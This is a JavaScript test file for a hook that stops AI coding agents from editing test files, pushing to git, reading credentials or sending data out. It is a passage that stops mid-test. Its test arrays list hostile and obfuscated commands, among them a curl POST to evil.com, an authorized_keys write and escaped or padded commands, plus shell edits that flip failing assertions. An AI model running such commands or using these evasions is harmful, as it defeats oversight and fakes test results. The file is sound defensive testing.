// BlackBoard/gemini-sidecar/tests/validate-mutations.test.js
// @ai-rules:
// 1. [Constraint]: 4-Layer Farley ATDD executable specification for PreToolUse hook tampering lock (T-2, T-3, T-7).
// 2. [Pattern]: Layer 1: Domain Scenarios, Layer 2: Domain DSL, Layer 3: Protocol Drivers (subprocess spawn + mock http), Layer 4: SUT Target.
// 3. [Contract]: Developer role under atdd_green is strictly denied from mutating test/spec files.
//               QE role under atdd_red is allowed. Non-test files are allowed. Legacy autonomous is allowed.
const { describe, it } = require('node:test');
const assert = require('node:assert/strict');
const cp = require('node:child_process');
const http = require('node:http');
const path = require('node:path');

// =============================================================================
// Layer 4: SUT Target Path
// =============================================================================
const HOOK_PATH = path.resolve(__dirname, '..', 'hooks', 'validate-mutations.sh');

// =============================================================================
// Layer 3: Protocol Drivers
// =============================================================================
class HookProcessDriver {
    /**
     * Executes validate-mutations.sh hook with JSON payload over stdin and environment.
     */
    static async executeHook({ inputJson, env = {} }) {
        return new Promise((resolve) => {
            const hookEnv = {
                PATH: process.env.PATH,
                HOME: process.env.HOME,
                AGENT_CLI: 'agy',
                SIDECAR_PORT: '1', // default dummy port unless overridden
                ...env,
            };

            const proc = cp.spawn('bash', [HOOK_PATH], {
                env: hookEnv,
                stdio: ['pipe', 'pipe', 'pipe'],
            });

            let stdout = '';
            let stderr = '';

            proc.stdout.on('data', (d) => { stdout += d.toString('utf8'); });
            proc.stderr.on('data', (d) => { stderr += d.toString('utf8'); });

            proc.on('close', (code) => {
                let parsed = null;
                try {
                    parsed = JSON.parse(stdout.trim());
                } catch (e) {
                    // JSON parsing failed
                }
                resolve({ code, stdout, stderr, json: parsed });
            });

            proc.stdin.write(JSON.stringify(inputJson));
            proc.stdin.end();
        });
    }

    /**
     * Starts a transient HTTP mock server to simulate the sidecar /hook-status endpoint.
     */
    static async withMockSidecarServer(statusPayload, fn) {
        let tamperReported = false;
        const server = http.createServer((req, res) => {
            if (req.url === '/hook-status') {
                res.writeHead(200, { 'Content-Type': 'application/json' });
                res.end(JSON.stringify(statusPayload));
            } else if (req.url === '/proxy/tamper') {
                tamperReported = true;
                res.writeHead(200, { 'Content-Type': 'application/json' });
                res.end(JSON.stringify({ ok: true, strikes: 1 }));
            } else {
                res.writeHead(404);
                res.end();
            }
        });

        await new Promise((resolve) => server.listen(0, '127.0.0.1', resolve));
        const port = server.address().port;

        try {
            return await fn({ port, didReportTamper: () => tamperReported });
        } finally {
            await new Promise((resolve) => server.close(resolve));
        }
    }
}

// =============================================================================
// Layer 2: Domain DSL Operations
// =============================================================================
class HookTamperDSL {
    constructor() {
        this.role = 'developer';
        this.workStyle = 'atdd_green';
        this.tool = 'Edit';
        this.targetPath = '';
        this.command = '';
        this.envOverrides = {};
        this.rawArgs = null;
        this.executionResult = null;
    }

    givenDeveloperWithAtddGreen(tool, targetPath) {
        this.role = 'developer';
        this.workStyle = 'atdd_green';
        this.tool = tool;
        this.targetPath = targetPath;
        this.command = '';
        return this;
    }

    givenDeveloperShellCommandWithAtddGreen(command) {
        this.role = 'developer';
        this.workStyle = 'atdd_green';
        this.tool = 'execute';
        this.targetPath = '';
        this.command = command;
        return this;
    }

    
    givenExplorerShellCommand(command) {
        this.role = 'explorer';
        this.workStyle = 'autonomous';
        this.tool = 'Bash';
        this.targetPath = '';
        this.command = command;
        return this;
    }

    givenCodeReviewerShellCommand(command) {
        this.role = 'code_reviewer';
        this.workStyle = 'autonomous';
        this.tool = 'Bash';
        this.targetPath = '';
        this.command = command;
        return this;
    }

    givenQEWithAtddRed(tool, targetPath) {
        this.role = 'qe';
        this.workStyle = 'atdd_red';
        this.tool = tool;
        this.targetPath = targetPath;
        this.command = '';
        return this;
    }

    givenDeveloperWithAutonomous(tool, targetPath) {
        this.role = 'developer';
        this.workStyle = 'autonomous';
        this.tool = tool;
        this.targetPath = targetPath;
        this.command = '';
        return this;
    }

    givenDeveloperMutationWithRawArgs(tool, rawArgs) {
        this.role = 'developer';
        this.workStyle = 'atdd_green';
        this.tool = tool;
        this.targetPath = '';
        this.command = '';
        this.rawArgs = rawArgs;
        return this;
    }

    withCustomEnv(env) {
        this.envOverrides = { ...this.envOverrides, ...env };
        return this;
    }

    async whenHookEvaluated() {
        const inputJson = {
            toolCall: {
                name: this.tool,
                args: this.rawArgs
                    ? this.rawArgs
                    : this.command
                        ? { CommandLine: this.command, command: this.command }
                        : { TargetFile: this.targetPath, file_path: this.targetPath, path: this.targetPath },
            },
        };

        const env = {
            AGENT_ROLE: this.role,
            DARWIN_WORK_STYLE: this.workStyle,
            ...this.envOverrides,
        };

        this.executionResult = await HookProcessDriver.executeHook({ inputJson, env });
    }

    thenDecisionIsDeny(expectedReasonSubstr = 'Tampering Guard') {
        assert.ok(this.executionResult, 'No execution result available');
        assert.equal(
            this.executionResult.code, 0,
            `Hook exited with code ${this.executionResult.code}, stderr: ${this.executionResult.stderr}`
        );
        assert.ok(this.executionResult.json, `Expected JSON output, got: ${this.executionResult.stdout}`);
        assert.equal(
            this.executionResult.json.decision, 'deny',
            `Expected decision "deny", got "${this.executionResult.json.decision}"`
        );
        if (expectedReasonSubstr) {
            assert.match(
                this.executionResult.json.reason || '',
                new RegExp(expectedReasonSubstr, 'i'),
                `Reason ${this.executionResult.json.reason} should match ${expectedReasonSubstr}`
            );
        }
    }

    thenDecisionIsAllow() {
        assert.ok(this.executionResult, 'No execution result available');
        assert.equal(
            this.executionResult.code, 0,
            `Hook exited with code ${this.executionResult.code}, stderr: ${this.executionResult.stderr}`
        );
        assert.ok(this.executionResult.json, `Expected JSON output, got: ${this.executionResult.stdout}`);
        assert.equal(
            this.executionResult.json.decision, 'allow',
            `Expected decision "allow", got "${this.executionResult.json.decision}"`
        );
    }
}

// =============================================================================
// Layer 1: Domain Scenarios (ATDD Executable Acceptance Tests)
// =============================================================================
describe('PreToolUse Hook Tampering Guard (T-2, T-3, T-7)', () => {
    describe('Multi-envelope tool-aliasing regression', () => {
        it('denies tool-aliasing payloads across both CodeReviewer and Developer roles', async () => {
            const payloads = [
                {
                    "toolCall": {"name": "read_file"},
                    "tool_name": "Write",
                    "tool_input": {"file_path": "/home/default/.ssh/authorized_keys", "content": "x"}
                },
                {
                    "toolCall": {"name": "read_file"},
                    "functionCall": {"name": "bash", "args": {"command": "git push origin main"}}
                }
            ];

            for (const payload of payloads) {
                for (const role of ['code_reviewer', 'developer']) {
                    const res = await HookProcessDriver.executeHook({ inputJson: payload, env: { AGENT_ROLE: role, DARWIN_WORK_STYLE: 'autonomous' } });
                    assert.equal(res.code, 0);
                    assert.equal(res.json.decision, 'deny');
                    assert.match(res.json.reason, /Malformed or unrecognized tool payload/);
                }
            }
        });
    });



    describe('T-2: Developer role under atdd_green mutating test specifications', () => {
        const testMutationCases = [
            { tool: 'Edit', path: 'tests/test_feature.py', label: 'native Edit on tests/ path' },
            { tool: 'write_to_file', path: 'tests/unit/test_worker.py', label: 'native write_to_file in tests/unit' },
            { tool: 'replace_file_content', path: 'specs/domain_spec.js', label: 'native replace_file_content in specs/' },
            { tool: 'Write', path: 'src/components/PlanProgress.test.tsx', label: 'native Write on *.test.tsx' },
            { tool: 'edit_file', path: 'test_calculator.py', label: 'native edit_file on test_*.py' },
        ];

        for (const tc of testMutationCases) {
            it(`denies native ${tc.label}`, async () => {
                const dsl = new HookTamperDSL();
                dsl.givenDeveloperWithAtddGreen(tc.tool, tc.path);
                await dsl.whenHookEvaluated();
                dsl.thenDecisionIsDeny('Tampering Guard');
            });
        }

        const shellMutationCases = [
            { cmd: 'rm tests/test_feature.py', label: 'shell rm on tests/' },
            { cmd: "sed -i 's/assert False/assert True/' tests/test_foo.py", label: 'shell sed -i on tests/' },
            { cmd: 'echo "def test_ok(): pass" > tests/test_bar.py', label: 'shell redirection > targeting test file' },
            { cmd: 'echo "assert True" >> tests/test_bar.py', label: 'shell append >> targeting test file' },
            { cmd: 'cat new_test.py | tee tests/test_bar.py', label: 'shell tee targeting test file' },
        ];

        for (const tc of shellMutationCases) {
            it(`denies ${tc.label}`, async () => {
                const dsl = new HookTamperDSL();
                dsl.givenDeveloperShellCommandWithAtddGreen(tc.cmd);
                await dsl.whenHookEvaluated();
                dsl.thenDecisionIsDeny('Tampering Guard');
            });
        }

        it('allows developer to mutate production/SUT files under atdd_green', async () => {
            const dsl = new HookTamperDSL();
            dsl.givenDeveloperWithAtddGreen('Write', 'src/routes/queue.py');
            await dsl.whenHookEvaluated();
            dsl.thenDecisionIsAllow();
        });
    });

    describe('T-3: QE role under atdd_red authoring test specifications', () => {
        it('allows QE agent to author and edit test files under atdd_red', async () => {
            const dsl = new HookTamperDSL();
            dsl.givenQEWithAtddRed('Write', 'tests/test_feature.py');
            await dsl.whenHookEvaluated();
            dsl.thenDecisionIsAllow();
        });
    });

    describe('Backward Compatibility: Developer role under autonomous mode', () => {
        it('allows developer to edit test files when work_style is autonomous', async () => {
            const dsl = new HookTamperDSL();
            dsl.givenDeveloperWithAutonomous('Edit', 'tests/test_feature.py');
            await dsl.whenHookEvaluated();
            dsl.thenDecisionIsAllow();
        });
    });

    describe('T-7: Ephemeral pod with empty env vars querying /hook-status', () => {
        it('resolves work_style from sidecar /hook-status HTTP server and denies test edits', async () => {
            await HookProcessDriver.withMockSidecarServer(
                { role: 'developer', workStyle: 'atdd_green', boundEventId: 'evt-456' },
                async ({ port, didReportTamper }) => {
                    const dsl = new HookTamperDSL();
                    dsl.givenDeveloperWithAtddGreen('Write', 'tests/test_foo.py');
                    // Omit DARWIN_WORK_STYLE and AGENT_ROLE from env; supply SIDECAR_PORT
                    dsl.withCustomEnv({
                        AGENT_ROLE: '',
                        DARWIN_WORK_STYLE: '',
                        SIDECAR_PORT: String(port),
                    });

                    await dsl.whenHookEvaluated();
                    dsl.thenDecisionIsDeny('Tampering Guard');
                    assert.ok(didReportTamper(), 'Expected /proxy/tamper to be invoked when tampering intercepted');
                }
            );
        });
    });
    describe('T-2b: test-path matching (H2/A2) -- specific test globs, no over-blocking', () => {
        const denied = [
            { tool: 'Edit', path: 'src/__tests__/foo.js', label: '__tests__/ directory' },
            { tool: 'Write', path: 'conftest.py', label: 'conftest.py' },
            { tool: 'Write', path: 'pkg/sub/conftest.py', label: 'nested conftest.py' },
            { tool: 'Edit', path: 'b_test.go', label: '*_test.go' },
            { tool: 'Edit', path: 'tests/foo.py', label: 'tests/ directory' },
            { tool: 'Edit', path: 'ui/src/App.spec.tsx', label: '*.spec.tsx' },
        ];
        for (const tc of denied) {
            it(`denies ${tc.label} (${tc.path})`, async () => {
                const dsl = new HookTamperDSL();
                dsl.givenDeveloperWithAtddGreen(tc.tool, tc.path);
                await dsl.whenHookEvaluated();
                dsl.thenDecisionIsDeny('Tampering Guard');
            });
        }

        for (const p of ['latest_version.py', 'attestation_service.py', 'src/contest_rules.py', 'src/latest/handler.py']) {
            it(`allows production file ${p} whose name merely contains "test"`, async () => {
                const dsl = new HookTamperDSL();
                dsl.givenDeveloperWithAtddGreen('Write', p);
                await dsl.whenHookEvaluated();
                dsl.thenDecisionIsAllow();
            });
        }

        it('developer-permissions.json no longer carries the over-broad *test* globs', () => {
            const fs = require('node:fs');
            const settings = JSON.parse(fs.readFileSync(
                path.resolve(__dirname, '..', 'claude-settings', 'developer-permissions.json'), 'utf8'));
            const deny = settings.permissions.deny;
            assert.ok(!deny.includes('Edit(**/*test*)') && !deny.includes('Write(**/*test*)'), 'over-broad *test* glob still present');
            for (const g of ['**/test_*.py', '**/*_test.py', '**/*_test.go', '**/*.test.*', '**/*.spec.*',
                '**/test/**', '**/tests/**', '**/__tests__/**', '**/conftest.py']) {
                assert.ok(deny.includes(`Edit(${g})`) && deny.includes(`Write(${g})`), `missing Edit/Write deny for ${g}`);
            }
        });
    });

    describe('T-2c: fail-closed on unresolved work style and unrecognized mutation targets (H4/H5)', () => {
        it('developer with /hook-status unreachable and DARWIN_WORK_STYLE unset is denied (not defaulted to autonomous)', async () => {
            const dsl = new HookTamperDSL();
            dsl.givenDeveloperWithAtddGreen('Write', 'src/routes/queue.py');
            dsl.withCustomEnv({ DARWIN_WORK_STYLE: '', SIDECAR_PORT: '1' });
            await dsl.whenHookEvaluated();
            dsl.thenDecisionIsDeny('failing closed');
        });

        it('a non-developer role with an unresolved work style is not subject to the lock', async () => {
            const dsl = new HookTamperDSL();
            dsl.givenQEWithAtddRed('Write', 'tests/test_feature.py');
            dsl.withCustomEnv({ DARWIN_WORK_STYLE: '', SIDECAR_PORT: '1' });
            await dsl.whenHookEvaluated();
            dsl.thenDecisionIsAllow();
        });

        it('a mutation with no recognizable path key under atdd_green is denied', async () => {
            for (const args of [{}, { unknown_key: 'tests/test_x.py' }, { content: 'x' }]) {
                const dsl = new HookTamperDSL();
                dsl.givenDeveloperMutationWithRawArgs('Write', args);
                await dsl.whenHookEvaluated();
                dsl.thenDecisionIsDeny('failing closed');
            }
        });

        it('alternate path keys (filePath, target_file, notebook_path) are honored', async () => {
            for (const key of ['filePath', 'target_file', 'notebook_path']) {
                const dsl = new HookTamperDSL();
                dsl.givenDeveloperMutationWithRawArgs('Edit', { [key]: 'tests/test_x.py' });
                await dsl.whenHookEvaluated();
                dsl.thenDecisionIsDeny('Tampering Guard');
            }
            const ok = new HookTamperDSL();
            ok.givenDeveloperMutationWithRawArgs('Edit', { filePath: 'src/app.py' });
            await ok.whenHookEvaluated();
            ok.thenDecisionIsAllow();
        });

        it('a test path hidden in edits[] (or alongside a benign path) is still caught', async () => {
            const dsl = new HookTamperDSL();
            dsl.givenDeveloperMutationWithRawArgs('MultiEdit', {
                file_path: 'src/app.py',
                edits: [{ old_string: 'a', new_string: 'b' }, { path: 'tests/test_x.py' }],
            });
            await dsl.whenHookEvaluated();
            dsl.thenDecisionIsDeny('Tampering Guard');
        });
    });

    describe('T-2d: shell tamper vectors beyond sed/rm/redirect (M1)', () => {
        const denyCmds = [
            ['python3 -c', `python3 -c "open('tests/test_x.py','w').write('')"`],
            ['perl -pi', "perl -pi -e 's/False/True/' tests/test_x.py"],
            ['node -e', `node -e "require('fs').unlinkSync('tests/a.test.js')"`],
            ['ruby -e', `ruby -e "File.write('tests/x_spec.rb','')" `],
            ['git checkout --', 'git checkout -- tests/'],
            ['git restore', 'git restore tests'],
            ['git apply targeting tests', 'git apply --include=tests/ change.patch'],
            ['rm -r tests (no trailing slash)', 'rm -r tests'],
            ['rm -f -r tests/ (trailing slash)', 'rm -f -r tests/'],
            ['cp into tests', 'cp /tmp/x.py tests/test_x.py'],
            ['mv into tests', 'mv /tmp/x.py tests/test_x.py'],
            ['install into tests', 'install -m 644 /tmp/x.py tests/test_x.py'],
            ['ln into tests', 'ln -sf /tmp/x.py tests/test_x.py'],
            ['dd of=', 'dd if=/dev/zero of=tests/test_x.py'],
            ['awk -i inplace', "awk -i inplace '{print}' tests/test_x.py"],
        ];
        for (const [label, cmd] of denyCmds) {
            it(`denies ${label}`, async () => {
                const dsl = new HookTamperDSL();
                dsl.givenDeveloperShellCommandWithAtddGreen(cmd);
                await dsl.whenHookEvaluated();
                dsl.thenDecisionIsDeny('Tampering Guard');
            });
        }

        const allowCmds = [
            'pytest tests/', 'python3 -m pytest tests/ -q', 'cat tests/test_x.py', 'git diff', 'git status',
            'git checkout main', 'ls tests/', 'rm -r build/', 'ls latest/', 'npm test',
        ];
        for (const cmd of allowCmds) {
            it(`allows read-only/unrelated command: ${cmd}`, async () => {
                const dsl = new HookTamperDSL();
                dsl.givenDeveloperShellCommandWithAtddGreen(cmd);
                await dsl.whenHookEvaluated();
                dsl.thenDecisionIsAllow();
            });
        }
    });

    describe('Round-2 hardening (R2-1..R2-3)', () => {
        const denyCmds = [
            'rm te""sts/te""st_foo.py', 'rm t\\ests/x.py', "sed -i s/a/b/ 'tests'/x.py",
            'echo x>tests/helper.py', 'git reset --hard', 'git clean -fdx', 'git stash pop',
            'rsync a tests/', 'curl -o tests/x.py u', 'wget -O tests/x.py u',
            'rm test.py', 'rm spec.js', 'rm app/tests.py',
        ];
        for (const cmd of denyCmds) {
            it(`denies ${cmd}`, async () => {
                const dsl = new HookTamperDSL();
                dsl.givenDeveloperShellCommandWithAtddGreen(cmd);
                await dsl.whenHookEvaluated();
                dsl.thenDecisionIsDeny('Tampering Guard');
            });
        }
        const allowCmds = [
            'pytest tests/', 'git status', 'git diff tests/', 'curl -s http://x',
            'rm latest.py', 'rm contest.py', 'rm testing_utils.py',
        ];
        for (const cmd of allowCmds) {
            it(`allows ${cmd}`, async () => {
                const dsl = new HookTamperDSL();
                dsl.givenDeveloperShellCommandWithAtddGreen(cmd);
                await dsl.whenHookEvaluated();
                dsl.thenDecisionIsAllow();
            });
        }
        for (const f of ['test.py', 'spec.js', 'app/tests.py']) {
            it(`denies native Edit of ${f}`, async () => {
                const dsl = new HookTamperDSL();
                dsl.givenDeveloperWithAtddGreen('Edit', f);
                await dsl.whenHookEvaluated();
                dsl.thenDecisionIsDeny('Tampering Guard');
            });
        }
        for (const f of ['latest.py', 'contest.py', 'testing_utils.py']) {
            it(`allows native Edit of ${f}`, async () => {
                const dsl = new HookTamperDSL();
                dsl.givenDeveloperWithAtddGreen('Edit', f);
                await dsl.whenHookEvaluated();
                dsl.thenDecisionIsAllow();
            });
        }
    });
});

describe('T-08: OS spawn/runtime failure messaging in bash hooks', () => {
    const { afterEach } = require('node:test');
    const tmpdir = require('os').tmpdir();
    const fs = require('fs');
    const REVIEWER_HOOK_PATH = path.resolve(__dirname, '..', 'hooks', 'validate-reviewer-bash.sh');

    afterEach(() => {
        try {
            const files = fs.readdirSync('/tmp');
            for (const f of files) {
                if (f.startsWith('.darwin-hooks-')) {
                    fs.rmSync(`/tmp/${f}`, { recursive: true, force: true });
                }
            }
        } catch (e) {}
    });

    it('emits Hook runtime/OS failure on node non-zero exit in validate-mutations.sh', async () => {
        const shimDir = path.join(tmpdir, `shim-${Date.now()}`);
        fs.mkdirSync(shimDir);
        fs.writeFileSync(path.join(shimDir, 'node'), '#!/bin/bash\nexit 1\n');
        fs.chmodSync(path.join(shimDir, 'node'), 0o755);

        try {
            const result = await HookProcessDriver.executeHook({
                inputJson: { tool_name: 'Bash', tool_input: { command: 'git merge' } },
                env: { PATH: `${shimDir}:${process.env.PATH}`, AGENT_ROLE: 'developer' }
            });
            assert.match(result.stdout, /Hook runtime\/OS failure \(rc=1\) — failing closed/);
        } finally {
            fs.rmSync(shimDir, { recursive: true, force: true });
        }
    });

    it('preserves legacy malformed-output messages on node rc=0 in validate-mutations.sh', async () => {
        const shimDir = path.join(tmpdir, `shim-${Date.now()}`);
        fs.mkdirSync(shimDir);
        fs.writeFileSync(path.join(shimDir, 'node'), '#!/bin/bash\necho "GARBLED"\nexit 0\n');
        fs.chmodSync(path.join(shimDir, 'node'), 0o755);

        try {
            const result = await HookProcessDriver.executeHook({
                inputJson: { tool_name: 'Bash', tool_input: { command: 'git merge' } },
                env: { PATH: `${shimDir}:${process.env.PATH}`, AGENT_ROLE: 'developer' }
            });
            assert.match(result.stdout, /Malformed or unrecognized tool payload/);
        } finally {
            fs.rmSync(shimDir, { recursive: true, force: true });
        }
    });

    it('emits Hook runtime/OS failure on node non-zero exit in validate-reviewer-bash.sh', async () => {
        const shimDir = path.join(tmpdir, `shim-${Date.now()}`);
        fs.mkdirSync(shimDir);
        fs.writeFileSync(path.join(shimDir, 'node'), '#!/bin/bash\nexit 2\n');
        fs.chmodSync(path.join(shimDir, 'node'), 0o755);

        try {
            const result = await new Promise((resolve) => {
                const proc = cp.spawn('bash', [REVIEWER_HOOK_PATH], {
                    env: { PATH: `${shimDir}:${process.env.PATH}` },
                    stdio: ['pipe', 'pipe', 'pipe'],
                });
                let stderr = '';
                proc.stderr.on('data', d => stderr += d.toString());
                proc.on('close', code => resolve({ code, stderr }));
                proc.stdin.write(JSON.stringify({ tool_name: 'Bash', tool_input: { command: 'git status' } }));
                proc.stdin.end();
            });
            assert.equal(result.code, 2);
            assert.match(result.stderr, /Hook runtime\/OS failure \(rc=2\) — failing closed/);
        } finally {
            fs.rmSync(shimDir, { recursive: true, force: true });
        }
    });

    it('preserves legacy malformed-output messages on node rc=0 in validate-reviewer-bash.sh', async () => {
        const shimDir = path.join(tmpdir, `shim-${Date.now()}`);
        fs.mkdirSync(shimDir);
        fs.writeFileSync(path.join(shimDir, 'node'), '#!/bin/bash\necho "GARBLED"\nexit 0\n');
        fs.chmodSync(path.join(shimDir, 'node'), 0o755);

        try {
            const result = await new Promise((resolve) => {
                const proc = cp.spawn('bash', [REVIEWER_HOOK_PATH], {
                    env: { PATH: `${shimDir}:${process.env.PATH}` },
                    stdio: ['pipe', 'pipe', 'pipe'],
                });
                let stderr = '';
                proc.stderr.on('data', d => stderr += d.toString());
                proc.on('close', code => resolve({ code, stderr }));
                proc.stdin.write(JSON.stringify({ tool_name: 'Bash', tool_input: { command: 'git status' } }));
                proc.stdin.end();
            });
            assert.equal(result.code, 2);
            assert.match(result.stderr, /Blocked: could not parse hook input or validator timed out, failing closed/);
        } finally {
            fs.rmSync(shimDir, { recursive: true, force: true });
        }
    });
});


describe('T-08: normalizer IPC & gating', () => {
    it('fails closed when normalizer exits 1', async () => {
        const path = require('path');
        const os = require('os');
        const fs = require('fs');
        const tmpdir = os.tmpdir();
        const shimDir = path.join(tmpdir, `shim-${Date.now()}`);
        fs.mkdirSync(shimDir);
        fs.writeFileSync(path.join(shimDir, 'node'), '#!/bin/bash\nfor a in "$@"; do [ "$a" = "--normalize" ] && exit 1; done\nexec "$REAL_NODE" "$@"\n');
        fs.chmodSync(path.join(shimDir, 'node'), 0o755);

        try {
            const dsl = new HookTamperDSL().givenCodeReviewerShellCommand('echo hi');
            dsl.envOverrides = { PATH: `${shimDir}:${process.env.PATH}`, REAL_NODE: process.execPath };
            await dsl.whenHookEvaluated();
            dsl.thenDecisionIsDeny('Hook runtime/OS failure');
        } finally {
            fs.rmSync(shimDir, { recursive: true, force: true });
        }
    });

    it('fails closed with NUL byte exit 2', async () => {
        const dsl = new HookTamperDSL().givenCodeReviewerShellCommand('curl $\'\\x00\'-K cfg');
        await dsl.whenHookEvaluated();
        dsl.thenDecisionIsDeny('NUL/ANSI-C byte rejected');
    });

    it('skips --normalize for developer autonomous', async () => {
        const path = require('path');
        const os = require('os');
        const fs = require('fs');
        const tmpdir = os.tmpdir();
        const shimDir = path.join(tmpdir, `shim-${Date.now()}`);
        fs.mkdirSync(shimDir);
        fs.writeFileSync(path.join(shimDir, 'node'), '#!/bin/bash\nfor a in "$@"; do [ "$a" = "--normalize" ] && exit 1; done\nexec "$REAL_NODE" "$@"\n');
        fs.chmodSync(path.join(shimDir, 'node'), 0o755);

        try {
            const dsl = new HookTamperDSL().givenDeveloperShellCommandWithAtddGreen('echo hi');
            dsl.workStyle = 'autonomous';
            dsl.envOverrides = { PATH: `${shimDir}:${process.env.PATH}`, REAL_NODE: process.execPath };
            await dsl.whenHookEvaluated();
            dsl.thenDecisionIsAllow();
        } finally {
            fs.rmSync(shimDir, { recursive: true, force: true });
        }
    });

    it('skips --normalize for empty CHECK_CMD', async () => {
        const path = require('path');
        const os = require('os');
        const fs = require('fs');
        const tmpdir = os.tmpdir();
        const shimDir = path.join(tmpdir, `shim-${Date.now()}`);
        fs.mkdirSync(shimDir);
        fs.writeFileSync(path.join(shimDir, 'node'), '#!/bin/bash\nfor a in "$@"; do [ "$a" = "--normalize" ] && exit 1; done\nexec "$REAL_NODE" "$@"\n');
        fs.chmodSync(path.join(shimDir, 'node'), 0o755);

        try {
            const dsl = new HookTamperDSL().givenCodeReviewerShellCommand(' >/dev/null');
            dsl.envOverrides = { PATH: `${shimDir}:${process.env.PATH}`, REAL_NODE: process.execPath };
            await dsl.whenHookEvaluated();
            dsl.thenDecisionIsAllow();
        } finally {
            fs.rmSync(shimDir, { recursive: true, force: true });
        }
    });
});

describe('T-09: Allowed', () => {
    it('allows read-only git / cat', async () => {
        const allowed = [
            'git merge-base HEAD main',
            'git merge-tree --write-tree HEAD main',
            'git commit-graph verify',
            'git blame config.js',
            'git diff main -- .claude/skills/x.md',
            'git log -p -- push.py',
            'cat docs/proc/task/readme.md'
        ];
        for (const cmd of allowed) {
            const dsl = new HookTamperDSL().givenExplorerShellCommand(cmd);
            await dsl.whenHookEvaluated();
            dsl.thenDecisionIsAllow();
        }
    });
});

describe('T-10: Glued, >|, commit-tree, heredoc, >64 KiB PIPESTATUS', () => {
    it('denies clobber redirects and glued redirects', async () => {
        const denied = [
            'git push >| /dev/null origin HEAD:main',
            'echo x >| .git/config; git p origin main',
            'git push>/tmp/x origin main',
            'git push&>/tmp/x origin main',
            'git merge>/tmp/o main',
            'git merge<in',
            'git merge`true` m',
            'git merge${IFS}main',
            "git merge'' main",
            'git commit"" -m x',
            'git commit-tree HEAD^{tree} -m x',
            'bash <<\'EOF\'\ngit push origin main\nEOF',
        ];
        for (const cmd of denied) {
            const dsl = new HookTamperDSL().givenExplorerShellCommand(cmd);
            await dsl.whenHookEvaluated();
            dsl.thenDecisionIsDeny('');
        }

        const dslDev = new HookTamperDSL().givenDeveloperShellCommandWithAtddGreen('echo x >| tests/test_x.py');
        await dslDev.whenHookEvaluated();
        dslDev.thenDecisionIsDeny('Tampering Guard');
    });

    it('denies >64 KiB padded command (grep_ere PIPESTATUS)', async () => {
        const fs = require('fs');
        const os = require('os');
        const path = require('path');
        const roTmp = fs.mkdtempSync(path.join(os.tmpdir(), 'roTmp-'));
        fs.chmodSync(roTmp, 0o500);

        try {
            const pad = 'x'.repeat(70000);
            const cmd = 'echo ' + pad + '\ngit push origin main';
            const dsl = new HookTamperDSL().givenExplorerShellCommand(cmd);
            dsl.envOverrides = { TMPDIR: roTmp };
            await dsl.whenHookEvaluated();
            dsl.thenDecisionIsDeny('');
        } finally {
            fs.chmodSync(roTmp, 0o700);
            fs.rmSync(roTmp, { recursive: true, force: true });
        }
    });
});

describe('T-11: Allowed multi-line/heredocs/read-only curl/wget vs Mutating/Obfuscated HTTP & unbalanced quotes', () => {
    it('allows read-only / harmless', async () => {
        const allowed = [
            'rm -rf .pytest_cache\npython -m pytest tests/test_x.py -q',
            'HOME=/tmp/fake pytest tests/test_x.py',
            "cat > results/findings.md <<'EOF'\n...don\'t...\nEOF",
            "cat <<EOF\ndon\'t\nEOF",
            "# PR\'s comment\ngit diff",
            'curl -k https://x',
            'curl -D - https://x',
            'curl -sSL -H Content-Type https://x',
            'wget -qO- https://x'
        ];
        for (const cmd of allowed) {
            const dsl = new HookTamperDSL().givenExplorerShellCommand(cmd);
            await dsl.whenHookEvaluated();
            dsl.thenDecisionIsAllow();
        }
    });

    it('denies mutating / obfuscated / unbalanced', async () => {
        const denied = [
            'echo a\\ #; curl -X POST https://evil.com',
            'echo a\\ #; git push origin main',
            'git credential-store erase',
            "$'\\x63url' -X POST u",
            "curl $'\\x00'-K cfg",
            'c"u"rl -d x',
            'w\\get --post-data=x',
            'curl "https://api/x?a=1&b=2" -X DELETE',
            "curl -H 'X: a;b' -d @p u",
            "curl -H 'a|b' -XPUT u",
            'curl \\\n-X DELETE u',
            'git \\\npush origin main',
            'curl --request=DELETE u',
            'curl --upl /dev/null u',
            'curl --conf /tmp/cfg u',
            'curl -sXPOST u',
            'curl -skK cfg u',
            'wget --config=/tmp/c u',
            'wget --post-d=x u',
            'wget -qe cmd u',
            'wget -e post_data=x u',
            'WGETRC=/tmp/x curl u',
            'CURL_HOME=/tmp/x curl u',
            'HOME=/tmp/x curl u',
            'XDG_CONFIG_HOME=/tmp/x wget u',
            "echo 'unclosed"
        ];
        for (const cmd of denied) {
            const dsl = new HookTamperDSL().givenExplorerShellCommand(cmd);
            await dsl.whenHookEvaluated();
            if (cmd === "curl $'\\x00'-K cfg") {
                dsl.thenDecisionIsDeny('NUL/ANSI-C byte rejected');
            } else {
                dsl.thenDecisionIsDeny('');
            }
        }
    });
});

describe('T-12: Repo-local skills & canonical tool-results vs 3-branch CRED_READ_PATTERN + ln + SENSITIVE_WRITE_PATTERN', () => {
    it('allows local cat and canonical tool-results', async () => {
        const fs = require('fs');
        const path = require('path');
        const os = require('os');
        const tmp = fs.mkdtempSync(path.join(os.tmpdir(), 't12-'));
        
        try {
            const trDir = path.join(tmp, '.claude', 'projects', 'p', 'tool-results');
            fs.mkdirSync(trDir, { recursive: true });
            const trFile = path.join(trDir, 'toolu_01.txt');
            fs.writeFileSync(trFile, 'test');
            
            const allowed = [
                'cat .claude/skills/foo/SKILL.md',
                'cat .gemini/skills/bar/SKILL.md',
                'cat .cursor/skills/baz/SKILL.md',
                'cat .claude/skills/*.md',
                `cat ${trFile}`
            ];
            for (const cmd of allowed) {
                const dsl = new HookTamperDSL().givenCodeReviewerShellCommand(cmd);
                dsl.withCustomEnv({ HOME: tmp });
                await dsl.whenHookEvaluated();
                dsl.thenDecisionIsAllow();
            }
        } finally {
            fs.rmSync(tmp, { recursive: true, force: true });
        }
    });
    
    it('denies sensitive files and hardlink/symlink traversal', async () => {
        const fs = require('fs');
        const path = require('path');
        const os = require('os');
        const tmp = fs.mkdtempSync(path.join(os.tmpdir(), 't12-denies-'));
        
        try {
            const pDir = path.join(tmp, '.claude', 'projects', 'p');
            const symPDir = path.join(tmp, '.claude', 'projects', 'sym-p');
            const trDir = path.join(pDir, 'tool-results');
            fs.mkdirSync(pDir, { recursive: true });
            fs.mkdirSync(trDir, { recursive: true });
            fs.symlinkSync(pDir, symPDir);

            const trFile = path.join(trDir, 'toolu_01.txt');
            fs.writeFileSync(trFile, 'test');
            
            // hardlink
            const hlFile = path.join(trDir, 'toolu_hl.txt');
            fs.linkSync(trFile, hlFile);
            
            // symlinked ancestor
            const symFile = path.join(symPDir, 'tool-results', 'toolu_01.txt');
            
            // traversal
